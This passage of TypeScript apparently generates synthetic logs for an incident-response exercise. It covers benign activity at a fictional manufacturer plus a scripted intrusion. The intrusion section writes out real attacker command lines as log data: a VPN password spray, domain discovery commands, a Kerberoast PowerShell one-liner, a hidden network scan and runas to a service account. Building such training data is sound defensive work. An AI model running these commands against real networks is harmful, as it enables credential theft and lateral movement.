  for (const [who, t, caller] of [["u.oates", at(9, 8, 3, 12), "KC-ENG-WS07"], ["k.ivey", at(9, 9, 41, 50), "KC-HR-WS02"], ["j.rourke", at(10, 7, 58, 4), "KC-FIN-WS03"]] as [string, string, string][]) {
    b.ev(t, "KC-DC01", 4740, { Account: `${NB}\\${who}`, AccountType: "User", SubjectUserName: "KC-DC01$", TargetUserName: who, TargetDomainName: caller, TargetSid: sidOf(who) });
  }
  b.ev(at(10, 8, 14, 22), "KC-DC01", 4724, { Account: `${NB}\\adm.k.lisle`, AccountType: "User", SubjectUserName: "adm.k.lisle", TargetUserName: "j.rourke", TargetDomainName: NB, TargetSid: sidOf("j.rourke") });
  b.ev(at(10, 8, 14, 22), "KC-DC01", 4738, { Account: `${NB}\\adm.k.lisle`, AccountType: "User", SubjectUserName: "adm.k.lisle", TargetUserName: "j.rourke", TargetDomainName: NB, TargetSid: sidOf("j.rourke") });
  // A new joiner on Monday (help desk): created, enabled, password set, added to a normal group.
  const nj = "y.treharne";
  for (const id of [4720, 4722, 4724, 4738]) b.ev(at(9, 10, 22, 5), "KC-DC01", id, { Account: `${NB}\\adm.k.lisle`, AccountType: "User", SubjectUserName: "adm.k.lisle", TargetUserName: nj, TargetDomainName: NB, TargetSid: sidOf(nj) });
  b.ev(at(9, 10, 23, 40), "KC-DC01", 4728, { Account: `${NB}\\adm.k.lisle`, AccountType: "User", SubjectUserName: "adm.k.lisle", TargetUserName: "Engineering-RW", TargetDomainName: NB, TargetSid: `${SID}-1305`, MemberName: `CN=Yestin Treharne,OU=Engineering,OU=Staff,DC=kittering,DC=example`, MemberSid: sidOf(nj) });

  // Admins work from KC-JMP01 in office hours.
  for (const d of WORKDAYS) {
    for (let i = 0; i < 6; i++) {
      const who = b.pick(ADMINS);
      const target = b.pick(["KC-DC01", "KC-SQL01", "KC-APP01", "KC-PRN01", "KC-BKP01", "KC-WSUS01", "KC-SYNC01"]);
      const t = at(d, 8 + b.int(8), b.int(60), b.int(60));
      b.logon(addSec(t, -40), "KC-JMP01", who, 10, b.pick(WORKSTATIONS.slice(0, 3))[1], { ws: "KC-ENG-WS02", admin: true });
      b.rdp(t, target, who, HOST_IP["KC-JMP01"], "KC-JMP01", true);
    }
  }

  // Field engineers on the VPN (weekdays), Mel's own sessions and his RDP to the support server.
  const others = ENGINEERS.filter(e => e !== "m.hesketh");
  const engHome = (e: string) => `192.0.2.${[1, 2, 3, 4, 6, 7, 8, 11, 12, 13, 14, 15, 17, 18, 19, 20, 21, 22, 23, 25, 26, 27, 28][ENGINEERS.indexOf(e) % 23]}`;
  for (const d of WORKDAYS) {
    for (let i = 0; i < 14; i++) {
      const e = others[(i * 3 + d) % others.length];
      const start = at(d, 7 + b.int(9), b.int(60), b.int(60));
      const tun = `10.73.250.${60 + i * 2 + (d - 9) * 30}`;
      b.vpn(e, engHome(e), tun, start, 1800 + b.int(14000));
      b.logon(addSec(start, -1), "KC-DC01", e, 8, FW_IN, { seOnly: true });
    }
  }
  // The address 10.73.250.41 earlier in the week: c.gilbart's Monday afternoon (the pool reuses addresses).
  b.vpn("c.gilbart", engHome("c.gilbart"), "10.73.250.41", at(9, 13, 6, 44), 7420);
  b.logon(at(9, 13, 6, 43), "KC-DC01", "c.gilbart", 8, FW_IN, { seOnly: true });
  // A laptop whose VPN drops and reconnects.
  b.vpn("f.prowse", engHome("f.prowse"), "10.73.250.88", at(10, 10, 2, 9), 412);
  b.vpn("f.prowse", engHome("f.prowse"), "10.73.250.91", at(10, 10, 9, 33), 9101);
  for (const [d, rem, tun] of c.melDays) {
    const start = at(d, 7, 14 + d, 20);
    b.vpn("m.hesketh", rem, tun, start, 9 * 3600 + 1200, "field-service", [52_000_000 + b.int(9_000_000), 1_010_000_000 + b.int(90_000_000)]);
    b.logon(addSec(start, -1), "KC-DC01", "m.hesketh", 8, FW_IN, { seOnly: true });
    const r1 = addSec(start, 600 + b.int(300));
    b.rdp(r1, "KC-P2-SUP01", "m.hesketh", tun, "KC-LT-MHESKETH", true);
    b.fwd(addSec(start, 9 * 3600), tun, HOST_IP["KC-P2-SUP01"], 3389, 40_000_000 + b.int(9_000_000), 900_000_000 + b.int(90_000_000), 9 * 3600 - 900, { app: "RDP", policy: "sslvpn-to-plant2" });
    for (let k = 0; k < 5; k++) {
      b.proc(addSec(r1, 300 + k * 3100), "KC-P2-SUP01", "m.hesketh", "PLCStudio.exe", "C:\\Program Files\\Kettlewell Automation\\PLC Studio 9", "\"PLCStudio.exe\" /project D:\\PLC\\Line2\\L2-Press.kap", "explorer.exe", "C:\\Windows\\Explorer.EXE", { integrity: "High" });
    }
    b.signin(addSec(start, 300), "m.hesketh", rem, { AppDisplayName: "Office 365 Exchange Online", AuthenticationRequirement: "multiFactorAuthentication" });
    b.signin(addSec(start, 4 * 3600), "m.hesketh", rem, { AppDisplayName: "Microsoft Teams", AuthenticationRequirement: "multiFactorAuthentication" });
  }
  // Staff portal (Entra ID SAML, MFA): office staff working from home.
  for (const d of WORKDAYS) for (let i = 0; i < 4; i++) {
    const who = STAFF[(i * 5 + d) % STAFF.length];
    b.vpn(who, `192.0.2.${34 + i + d}`, `10.73.251.${20 + i + (d - 9) * 10}`, at(d, 8 + b.int(8), b.int(60), b.int(60)), 3600 + b.int(12000), "staff");
  }

  // Cloud sign-ins: inside the plants (single factor, CA satisfied), from home or phones (MFA), typos.
  for (const d of [8, 9, 10, 11]) {
    const n = d === 8 ? 10 : d === 11 ? 26 : 100;
    for (let i = 0; i < n; i++) {
      const who = b.pick(STAFF);
      const inside = d !== 8 && b.r() < 0.75;
      const hour = d === 11 ? 6 + b.int(2) : d === 8 ? 9 + b.int(10) : inside ? 7 + b.int(10) : 6 + b.int(16);
      const app = b.pick(["Microsoft Teams", "Office 365 Exchange Online", "Office 365 SharePoint Online", "Microsoft Office", "OneDrive SyncEngine"]);
      const desktop = app === "Microsoft Office" || app === "OneDrive SyncEngine";
      if (inside) b.signin(at(d, hour, b.int(60), b.int(60)), who, FW_OUT, { AppDisplayName: app, ClientAppUsed: desktop ? "Mobile Apps and Desktop clients" : "Browser" });
      else {
        const phone = b.r() < 0.5;
        b.signin(at(d, hour, b.int(60), b.int(60)), who, `192.0.2.${45 + (STAFF.indexOf(who) % 14)}`, {
          AppDisplayName: app, AuthenticationRequirement: "multiFactorAuthentication", ClientAppUsed: phone || desktop ? "Mobile Apps and Desktop clients" : "Browser",
          UserAgent: phone ? UA_IOS : UA_EDGE, DeviceDetail: { deviceId: deviceId(who + (phone ? "-phone" : "")), operatingSystem: phone ? "Ios 18.1" : "Windows 11", browser: phone ? "Mobile Safari" : "Edge 130.0.0", isCompliant: true, isManaged: true },
        });
      }
    }
  }
  for (let i = 0; i < 9; i++) {
    const who = b.pick(STAFF);
    const t = at(b.pick(WORKDAYS), 7 + b.int(10), b.int(60), b.int(60));
    b.signin(t, who, FW_OUT, { ResultType: "50126", ResultDescription: "Error validating credentials due to invalid username or password.", ConditionalAccessStatus: "notApplied", AppDisplayName: "Office 365 Exchange Online" });
    b.signin(addSec(t, 40 + b.int(60)), who, FW_OUT, { AppDisplayName: "Office 365 Exchange Online" });
  }
  // j.rourke's Tuesday: locked out, reset by the help desk, signs in again.
  b.signin(at(10, 8, 21, 7), "j.rourke", FW_OUT, { AppDisplayName: "Microsoft Office", ClientAppUsed: "Mobile Apps and Desktop clients" });

  // Directory changes in Entra ID (AuditLogs).
  const auditRow = (time: string, op: string, cat: string, by: Row, target: string, type: string, props: Row[] = []) => b.audit.push({
    TimeGenerated: time, OperationName: op, Category: cat, Result: "success", InitiatedBy: by,
    TargetResources: [{ displayName: target, userPrincipalName: type === "User" ? target : undefined, type, id: guidOf(`${type}:${target}`), modifiedProperties: props }],
    LoggedByService: op === "User registered security info" ? "Authentication Methods" : "Core Directory", CorrelationId: b.guid(),
  });
  const admin = (who: string) => ({ user: { userPrincipalName: `${who}@${DOMAIN}`, displayName: displayName(who), ipAddress: FW_OUT, id: guidOf(`User:${who}@${DOMAIN}`) } });
  const syncApp = { app: { displayName: "ConnectSyncProvisioning_KC-SYNC01_5d1c07e2", appId: "6c1f4a2e-93b7-4d05-a8f1-2b9e7c40d318", servicePrincipalId: "0e8d3b51-27c4-4f6a-9b12-7a4c5e90f163" } };
  auditRow(at(9, 10, 52, 31), "Add user", "UserManagement", syncApp, `y.treharne@${DOMAIN}`, "User", [{ displayName: "OnPremisesSecurityIdentifier", newValue: `"${sidOf("y.treharne")}"` }]);
  auditRow(at(9, 11, 2, 14), "Add member to group", "GroupManagement", syncApp, "Engineering-RW", "Group");
  for (let i = 0; i < 30; i++) {
    const d = b.pick(WORKDAYS);
    const kind = b.int(5);
    const who = b.pick(STAFF);
    const t = at(d, 8 + b.int(9), b.int(60), b.int(60));
    if (kind === 0) auditRow(t, "Update user", "UserManagement", syncApp, `${who}@${DOMAIN}`, "User");
    else if (kind === 1) auditRow(t, "Add member to group", "GroupManagement", admin("adm.k.lisle"), b.pick(["Teams-Plant2-Shift", "M365-Licensing-E3", "Quality-Readers"]), "Group");
    else if (kind === 2) auditRow(t, "Update device", "Device", { app: { displayName: "Microsoft Intune", appId: "0000000a-0000-0000-c000-000000000000" } }, `KC-ENG-WS${p2(1 + b.int(18))}`, "Device");
    else if (kind === 3) auditRow(t, "User registered security info", "UserManagement", { user: { userPrincipalName: `${who}@${DOMAIN}`, displayName: displayName(who), id: guidOf(`User:${who}@${DOMAIN}`) } }, `${who}@${DOMAIN}`, "User");
    else auditRow(t, "Update group", "GroupManagement", admin("adm.r.okonedo"), b.pick(["VPN-Staff-SAML", "Plant2-Operators", "Finance-RW"]), "Group");
  }

  // Scheduled work on the servers (MDE): hourly tasks, SQL agent, Veeam, MES rotation with 7-Zip.
  for (let h = 0; h < 80; h += 1) {
    const t = new Date(Date.UTC(2026, 10, 8, 0, 0, 0) + h * 3600_000 + b.int(3000) * 1000).toISOString().replace(".000Z", "Z");
    if (t >= NOW) break;
    const host = b.pick(["KC-SQL01", "KC-APP01", "KC-MES01", "KC-FS02", "KC-DC01", "KC-PRN01", "KC-WSUS01"]);
    b.proc(t, host, "system", "MpCmdRun.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0", "\"MpCmdRun.exe\" -SignatureUpdate -ScheduleJob -RestrictPrivileges", "svchost.exe", "svchost.exe -k netsvcs -p -s Schedule", { domain: "NT AUTHORITY", integrity: "System" });
    b.proc(addSec(t, 120), b.pick(HMIS), "p2.operator", "LineView.exe", "C:\\Program Files\\Kettlewell Automation\\LineView", "\"LineView.exe\" /kiosk /line 2", "explorer.exe", "C:\\Windows\\Explorer.EXE", { integrity: "Medium" });
  }
  for (const d of [8, 9, 10, 11]) {
    b.logon(at(d, 0, 30, 2), "KC-MES01", "svc_mesapp", 4, "-", {});
    b.proc(at(d, 0, 30, 4), "KC-MES01", "svc_mesapp", "7z.exe", "C:\\Program Files\\7-Zip", `"7z.exe" a -tzip D:\\MES\\Archive\\mes-log-2026110${d - 1}.zip D:\\MES\\Logs\\*.log`, "cmd.exe", "cmd.exe /c D:\\MES\\Scripts\\rotate.cmd", { integrity: "High" });
  }
  for (let i = 0; i < 24; i++) {
    const d = b.pick(WORKDAYS);
    const host = b.pick(HMIS);
    const [f, dir, cl] = b.pick([
      ["msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application", "\"msedge.exe\" --kiosk http://kc-mes01.kittering.example/line2"],
      ["LineView.exe", "C:\\Program Files\\Kettlewell Automation\\LineView", "\"LineView.exe\" /kiosk /line 2"],
      ["notepad.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\notepad.exe\" D:\\Line2\\shift-notes.txt"],
    ]);
    b.proc(at(d, 6 + b.int(12), b.int(60), b.int(60)), host, "p2.operator", f, dir, cl, "explorer.exe", "C:\\Windows\\Explorer.EXE", { integrity: "Medium" });
  }
  for (const d of WORKDAYS) for (let i = 0; i < 6; i++) {
    const host = b.pick(["KC-SQL01", "KC-APP01", "KC-PRN01", "KC-WSUS01", "KC-SYNC01", "KC-DC01"]);
    const who = b.pick(ADMINS);
    const t = at(d, 8 + b.int(8), b.int(60), b.int(60));
    b.rdp(addSec(t, -60), host, who, HOST_IP["KC-JMP01"], "KC-JMP01", true);
    const [f, dir, cl] = b.pick([
      ["mmc.exe", "C:\\Windows\\System32", "\"C:\\Windows\\System32\\mmc.exe\" C:\\Windows\\System32\\services.msc"],
      ["powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0", "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\""],
      ["ServerManager.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\ServerManager.exe\""],
    ]);
    b.proc(t, host, who, f, dir, cl, "explorer.exe", "C:\\Windows\\Explorer.EXE", {});
  }

  // Normal network: Windows Update and Defender cloud (Microsoft domains), SMB to the file server.
  const msUrls = ["wdcp.microsoft.com", "fe3cr.delivery.mp.microsoft.com", "settings-win.data.microsoft.com", "go.microsoft.com", "officecdn.microsoft.com"];
  for (let i = 0; i < 150; i++) {
    const d = 8 + b.int(4);
    const t = at(d, d === 11 ? b.int(8) : b.int(24), b.int(60), b.int(60));
    if (t >= NOW) continue;
    const host = b.pick([...SERVERS.filter(s => s !== "KC-SCAN01"), ...HMIS]);
    b.net(t, host, `192.0.2.${[200, 202, 203, 206, 207, 209, 210][b.int(7)]}`, 443, b.pick(["MsSense.exe", "svchost.exe", "MsMpEng.exe"]), "", "system", { url: b.pick(msUrls) });
  }
  for (const d of WORKDAYS) for (let i = 0; i < 18; i++) {
    const host = b.pick(HMIS);
    b.net(at(d, 7 + b.int(10), b.int(60), b.int(60)), host, HOST_IP["KC-FS02"], 445, "System", "", "system");
  }
  for (let i = 0; i < 40; i++) {
    const d = b.pick(WORKDAYS);
    const host = b.pick(HMIS);
    b.net(at(d, 6 + b.int(14), b.int(60), b.int(60)), host, HOST_IP["KC-MES01"], 80, "msedge.exe", "\"msedge.exe\" --kiosk http://kc-mes01.kittering.example/line2", "p2.operator", { url: "kc-mes01.kittering.example" });
  }
  // Server egress through the firewall: updates, the ERP vendor's licence check (summarised sessions).
  for (let i = 0; i < 130; i++) {
    const d = 8 + b.int(4);
    const t = at(d, d === 11 ? b.int(8) : b.int(24), b.int(60), b.int(60));
    if (t >= NOW) continue;
    const host = b.pick(["KC-WSUS01", "KC-APP01", "KC-SQL01", "KC-DC01", "KC-MES01", "KC-FS02", "KC-PRN01"]);
    b.fwd(t, HOST_IP[host], `192.0.2.${[200, 202, 203, 206, 207][b.int(5)]}`, 443, 20_000 + b.int(4_000_000), 200_000 + b.int(400_000_000), 5 + b.int(900), { host: b.pick(msUrls) });
  }
}

// ─── Veeam, patch night, the scan, svc_sqlbak ────────────────────────────────

function routines(b: Builder) {
  const { c } = b;
  // svc_sqlbak: nightly batch at 01:00 on its two hosts (type 4), service starts after the patch reboot (type 5).
  for (const d of [8, 9, 10, 11]) for (const host of ["KC-SQL01", "KC-BKP01"]) {
    const t = at(d, 1, 0, 2 + b.int(20));
    b.logon(t, host, "svc_sqlbak", 4, "-", {});
    b.proc(addSec(t, 3), host, "svc_sqlbak", "SQLCMD.EXE", "C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn", "SQLCMD.EXE -S KC-SQL01 -E -i D:\\Jobs\\nightly-backup.sql", "taskeng.exe", "taskeng.exe {6A3F0C21-8D4B-4E7A-9C15-2F7B3D9E1A40}", { grand: "svchost.exe" });
  }
  // Veeam offsite copy to Cobbold Hosting: 5 sessions of about 8.2 GB a night, VeeamAgent.exe to port 6180.
  for (const d of [8, 9, 10, 11]) {
    const base = 60 + c.veeamShift;
    for (let s = 0; s < 5; s++) {
      const start = at(d, 0, base + s * 2, 10 + b.int(40));
      const sport = b.net(start, "KC-BKP01", VEEAM_IP, 6180, "VeeamAgent.exe", "\"C:\\Program Files (x86)\\Veeam\\Backup Transport\\x64\\VeeamAgent.exe\" -l startbackupclient", "svc_veeam");
      const dur = 7000 + s * 900 + b.int(400);
      b.fwd(addSec(start, dur), HOST_IP["KC-BKP01"], VEEAM_IP, 6180, 8_120_000_000 + b.int(180_000_000), 40_000_000 + b.int(9_000_000), dur, { app: "Veeam.Cloud.Connect", policy: "bkp-offsite-cobbold", sport });
    }
    for (const ext of ["vbk", "vib"]) b.file(at(d, 0, 58, 40), "KC-BKP01", "FileCreated", `KC-FS02-2026-11-${p2(d)}T003000.${ext}`, "E:\\Backups\\Daily", ext === "vbk" ? 612_000_000_000 : 9_800_000_000 + b.int(900_000_000), "VeeamAgent.exe", "", "svc_veeam");
  }

  // Patch Tuesday night, adm.r.okonedo from KC-JMP01 (change CHG0041187). SUP01 is patched by WSUS, no RDP.
  const patch = ["KC-DC02", "KC-SQL01", "KC-APP01", "KC-FS02", "KC-DC01", "KC-BKP01", "KC-PRN01", "KC-MES01"];
  b.logon(at(10, 20, 3, 11), "KC-JMP01", "adm.r.okonedo", 10, "10.73.10.22", { ws: "KC-ENG-WS02", admin: true });
  const patchTimes: Record<string, string> = {};
  patch.forEach((host, i) => {
    const t = host === "KC-FS02" ? at(10, 21, 41, 6) : at(10, 20, 5 + i * 17, 30 + b.int(20));
    patchTimes[host] = t;
    b.rdp(t, host, "adm.r.okonedo", HOST_IP["KC-JMP01"], "KC-JMP01", true);
    b.proc(addSec(t, 90), host, "adm.r.okonedo", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0", "powershell.exe -NoProfile -Command Install-WindowsUpdate -KBArticleID KB5070881 -AcceptAll -IgnoreReboot", "explorer.exe", "C:\\Windows\\Explorer.EXE", {});
    b.proc(addSec(t, 140), host, "system", "TiWorker.exe", "C:\\Windows\\WinSxS\\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.20348.4290_none_2b7e1b2f9d6d3c1a", "C:\\Windows\\winsxs\\amd64_microsoft-windows-servicingstack\\TiWorker.exe -Embedding", "svchost.exe", "svchost.exe -k DcomLaunch -p", { domain: "NT AUTHORITY", integrity: "System" });
    b.file(addSec(t, 200), host, "FileCreated", "windows10.0-kb5070881-x64.msu", "C:\\Windows\\SoftwareDistribution\\Download\\4b1c", 412_337_152, "svchost.exe", "svchost.exe -k netsvcs -p -s wuauserv", "system");
    // The Defender engine update's kernel driver service, then the reboot.
    const drv = `MpKsl${b.hex(8)}`;
    b.ev(addSec(t, 260), host, 4697, {
      Account: `${NB}\\${host}$`, AccountType: "Machine", SubjectUserName: `${host}$`, ServiceName: drv,
      ServiceFileName: `C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{${b.guid().toUpperCase()}}\\MpKslDrv.sys`, ServiceType: "0x1", ServiceStartType: "3", ServiceAccount: "",
    });
    const boot = addSec(t, 540 + b.int(120));
    b.ev(boot, host, 4608, { Account: "", AccountType: "Machine" });
    if (host === "KC-SQL01" || host === "KC-BKP01") b.logon(addSec(boot, 75), host, "svc_sqlbak", 5, "-", {});
    if (host === "KC-BKP01") b.logon(addSec(boot, 80), host, "svc_veeam", 5, "-", {});
    if (host === "KC-MES01") b.logon(addSec(boot, 80), host, "svc_mesapp", 5, "-", {});
  });

  // Tuesday authenticated scan from KC-SCAN01 as svc_vulnscan, 21:00 to 22:28 (an hour later in the shadow).
  const s0 = 21 * 60 + c.scanShift;
  const scanTargets = SERVERS.filter(s => s !== "KC-SCAN01");
  scanTargets.forEach((host, i) => b.logon(at(10, 0, s0 + 4 + i * 6, b.int(60)), host, "svc_vulnscan", 3, HOST_IP["KC-SCAN01"], { ws: "KC-SCAN01" }));
  // The sweep: 56 distinct internal addresses in under ten minutes (the internal sweep rule fires on it).
  const swept = [...Object.values(HOST_IP).filter(ip => ip !== HOST_IP["KC-SCAN01"]), ...WORKSTATIONS.map(w => w[1]), ...Array.from({ length: 12 }, (_, i) => `10.73.32.${40 + i}`)];
  swept.slice(0, 56).forEach((ip, i) => {
    b.net(at(10, 0, s0 + 1, 5 + i * 9), "KC-SCAN01", ip, [445, 135, 22, 3389, 5985, 443][i % 6], "nessusd.exe", "\"C:\\Program Files\\Tenable\\Nessus\\nessusd.exe\" --scan kc-weekly-auth", "system", { action: i % 3 === 0 ? "ConnectionFailed" : "ConnectionSuccess" });
  });
  // A printer driver install on the print server (Tuesday morning): benign service install.
  const prnId = b.rdp(at(10, 9, 18, 5), "KC-PRN01", "adm.k.lisle", HOST_IP["KC-JMP01"], "KC-JMP01", true);
  b.ev(at(10, 9, 22, 47), "KC-PRN01", 4697, { Account: `${NB}\\adm.k.lisle`, AccountType: "User", SubjectUserName: "adm.k.lisle", SubjectLogonId: prnId, ServiceName: "PrintDriverIsolationHost", ServiceFileName: "C:\\Windows\\System32\\spool\\drivers\\x64\\3\\PrintIsolationHost.exe", ServiceType: "0x10", ServiceStartType: "3", ServiceAccount: "LocalSystem" });
}

// ─── The intrusion ────────────────────────────────────────────────────────────

function intrusion(b: Builder) {
  const { c } = b;
  const SUP = "KC-P2-SUP01", SUP_IP = HOST_IP[SUP];

  // A1: round-robin spray, three passes, m.hesketh last in each pass (his third try succeeds).
  const names = [...c.sprayReal.filter(n => n !== "m.hesketh"), ...c.sprayFake];
  // Interleave real and invented names so the list reads like a scraped staff list.
  const order: string[] = [];
  const reals = names.filter(n => c.sprayReal.includes(n)), fakes = names.filter(n => c.sprayFake.includes(n));
  while (reals.length || fakes.length) { if (fakes.length) order.push(fakes.shift()!); if (reals.length) order.push(reals.shift()!); if (fakes.length) order.push(fakes.shift()!); }
  order.push("m.hesketh");
  const attempts = [...order, ...order, ...order.slice(0, -1)];
  const t0 = Date.parse(at(9, 1, 12, 5)), t1 = Date.parse(at(9, 1, 57, 48));
  attempts.forEach((user, i) => {
    const t = new Date(t0 + Math.round((i * (t1 - t0)) / (attempts.length - 1))).toISOString().replace(/\.\d{3}Z$/, "Z");
    b.fgt(t, "39426", { DestinationUserName: user, SourceIP: "", Reason: "", Message: "SSL user failed to logged in", AdditionalExtensions: `FTNTFGTlogid=0101039426;FTNTFGTremip=${SPRAY_IP};FTNTFGTtunneltype=ssl-web;FTNTFGTrealm=field-service` });
    const fake = c.sprayFake.includes(user);
    b.ev(addSec(t, -1), "KC-DC01", 4625, {
      Account: `${NB}\\${user}`, AccountType: "User", SubjectUserName: "KC-DC01$", TargetUserName: user, TargetDomainName: NB, LogonType: 8,
      LogonProcessName: "Advapi  ", AuthenticationPackageName: "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0", IpAddress: FW_IN, IpPort: String(b.port()),
      WorkstationName: "-", Status: "0xc000006d", SubStatus: fake ? "0xc0000064" : "0xc000006a",
    });
  });
  // A2: the success is the pair of tunnel-up rows.
  const a2 = at(9, 1, 58, 41);
  b.logon(addSec(a2, -1), "KC-DC01", "m.hesketh", 8, FW_IN, { seOnly: true });
  b.vpn("m.hesketh", SPRAY_IP, c.tunnel1, a2, 2729, "field-service", [6_911_402, 93_118_655]);
  // A3: RDP to the support server (his usual target), from the actor's own machine name.
  const a3 = at(9, 2, 3, 15);
  b.rdp(a3, SUP, "m.hesketh", c.tunnel1, "WIN-8J3QK2TP1LS", true);
  b.fwd(at(9, 2, 44, 2), c.tunnel1, SUP_IP, 3389, 6_204_771, 88_412_930, 2445, { app: "RDP", policy: "sslvpn-to-plant2" });
  // A4: discovery.
  const shell = b.proc(at(9, 2, 6, 2), SUP, "m.hesketh", "cmd.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\cmd.exe\"", "explorer.exe", "C:\\Windows\\Explorer.EXE", { grand: "userinit.exe", se4688: true });
  const disco: [string, string, string, number][] = [
    ["nltest.exe", "nltest  /dclist:kittering.example", "02:06:30", 0],
    ["net.exe", "net  group \"Domain Admins\" /domain", "02:08:12", 0],
    ["net.exe", "net  group \"Domain Computers\" /domain", "02:10:47", 0],
    ["setspn.exe", "setspn.exe  -T kittering.example -Q */*", "02:14:02", 0],
  ];
  for (const [file, cmd, hms] of disco) {
    const [h, m, s] = hms.split(":").map(Number);
    b.proc(at(9, h, m, s), SUP, "m.hesketh", file, "C:\\Windows\\System32", cmd, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: shell, grand: "explorer.exe", se4688: true });
  }
  // A5: Kerberoast with built-in PowerShell; the DC of Telford's site answers.
  b.proc(at(9, 2, 31, 38), SUP, "m.hesketh", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0",
    "powershell.exe -nop -c \"Add-Type -AssemblyName System.IdentityModel; (New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList 'MSSQLSvc/KC-SQL01.kittering.example:1433').GetRequest()\"",
    "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: shell, grand: "explorer.exe", se4688: true });
  b.ev(at(9, 2, 31, 40), "KC-DC02", 4769, {
    Account: `m.hesketh@${DOMAIN.toUpperCase()}`, AccountType: "User", TargetUserName: `m.hesketh@${DOMAIN.toUpperCase()}`, TargetDomainName: DOMAIN.toUpperCase(),
    ServiceName: "svc_sqlbak", TicketEncryptionType: "0x17", TicketOptions: "0x40810000", Status: "0x0", IpAddress: `::ffff:${SUP_IP}`, IpPort: String(b.port()),
  });

  // B1, B2: night two.
  const b1 = at(10, 22, 47, 12);
  b.logon(addSec(b1, -1), "KC-DC01", "m.hesketh", 8, FW_IN, { seOnly: true });
  b.vpn("m.hesketh", c.night2Ip, "10.73.250.41", b1, 19_620, "field-service", [19_204_377, 301_558_102]);
  const b2 = at(10, 22, 49, 30);
  b.rdp(b2, SUP, "m.hesketh", "10.73.250.41", "WIN-8J3QK2TP1LS", true, "0x2f41c7a");
  b.fwd(at(11, 4, 14, 8), "10.73.250.41", SUP_IP, 3389, 18_440_916, 287_903_355, 19_478, { app: "RDP", policy: "sslvpn-to-plant2" });
  // B3: the password works in the cloud, MFA holds.
  for (const t of [at(10, 22, 51, 3), at(10, 22, 51, 40)]) {
    b.signin(t, "m.hesketh", c.night2Ip, {
      AppDisplayName: "Office 365 Exchange Online", ResultType: "50074", ResultDescription: "Strong Authentication is required.", ConditionalAccessStatus: "notApplied",
      AuthenticationRequirement: "multiFactorAuthentication", UserAgent: UA_ACTOR, DeviceDetail: { deviceId: "", operatingSystem: "Windows 10", browser: "Chrome 129.0.0", isCompliant: false, isManaged: false },
    });
  }
  // B3a: SoftPerfect NetScan from the beachhead, 38 live hosts on the two server subnets.
  const shell2 = b.proc(at(10, 22, 52, 40), SUP, "m.hesketh", "cmd.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\cmd.exe\"", "explorer.exe", "C:\\Windows\\Explorer.EXE", { grand: "userinit.exe", se4688: true });
  b.file(at(10, 22, 53, 1), SUP, "FileCreated", "netscan.exe", "C:\\ProgramData\\ns", 9_861_632, "rdpclip.exe", "rdpclip", "m.hesketh");
  b.proc(at(10, 22, 53, 20), SUP, "m.hesketh", "netscan.exe", "C:\\ProgramData\\ns", "C:\\ProgramData\\ns\\netscan.exe /hide /auto:C:\\ProgramData\\ns\\o.xml /range:10.73.1.1-10.73.1.254 /range:10.73.32.1-10.73.32.254", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: shell2, grand: "explorer.exe", se4688: true });
  const live = [...SERVERS.map(s => HOST_IP[s]).filter(ip => ip !== SUP_IP), ...Array.from({ length: 26 }, (_, i) => i < 14 ? `10.73.1.${60 + i * 3}` : `10.73.32.${40 + (i - 14)}`)].slice(0, 38);
  for (let i = 0; i < 60; i++) {
    const ip = live[i % live.length];
    b.net(addSec(at(10, 22, 53, 22), Math.round(i * 2.4)), SUP, ip, [445, 135, 3389, 5985][Math.floor(i / live.length) + (i % 2)], "netscan.exe", "C:\\ProgramData\\ns\\netscan.exe /hide /auto:C:\\ProgramData\\ns\\o.xml /range:10.73.1.1-10.73.1.254 /range:10.73.32.1-10.73.32.254", "m.hesketh", { action: i % 5 === 4 ? "ConnectionFailed" : "ConnectionSuccess" });
  }
  b.file(at(10, 22, 55, 48), SUP, "FileCreated", "o.xml", "C:\\ProgramData\\ns", 88_314, "netscan.exe", "C:\\ProgramData\\ns\\netscan.exe /hide /auto:C:\\ProgramData\\ns\\o.xml", "m.hesketh");

  // B4: runas svc_sqlbak (Secondary Logon), B4b: mstsc to the DC as svc_sqlbak.
  b.ev(at(10, 22, 56, 10), SUP, 4648, {
    Account: `${NB}\\m.hesketh`, AccountType: "User", SubjectUserName: "m.hesketh", TargetUserName: "svc_sqlbak", TargetDomainName: NB, TargetServerName: "localhost",
    ProcessName: "C:\\Windows\\System32\\svchost.exe", IpAddress: "::1", IpPort: "0",
  });
  b.tgt(at(10, 22, 56, 9), "KC-DC02", "svc_sqlbak", SUP_IP);
  b.logon(at(10, 22, 56, 10), SUP, "svc_sqlbak", 2, "::1", { ws: SUP, admin: true });
  const rshell = b.proc(at(10, 22, 56, 11), SUP, "svc_sqlbak", "cmd.exe", "C:\\Windows\\System32", "cmd.exe", "runas.exe", "runas  /user:KITTERING\\svc_sqlbak cmd.exe", { grand: "cmd.exe", se4688: true });
  b.proc(at(10, 22, 56, 9), SUP, "m.hesketh", "runas.exe", "C:\\Windows\\System32", "runas  /user:KITTERING\\svc_sqlbak cmd.exe", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: shell2, grand: "explorer.exe", se4688: true });
  b.proc(at(10, 22, 57, 31), SUP, "svc_sqlbak", "mstsc.exe", "C:\\Windows\\System32", "mstsc.exe  /v:KC-DC01", "cmd.exe", "cmd.exe", { ppid: rshell, grand: "runas.exe", se4688: true });
  b.ev(at(10, 22, 57, 49), SUP, 4648, {
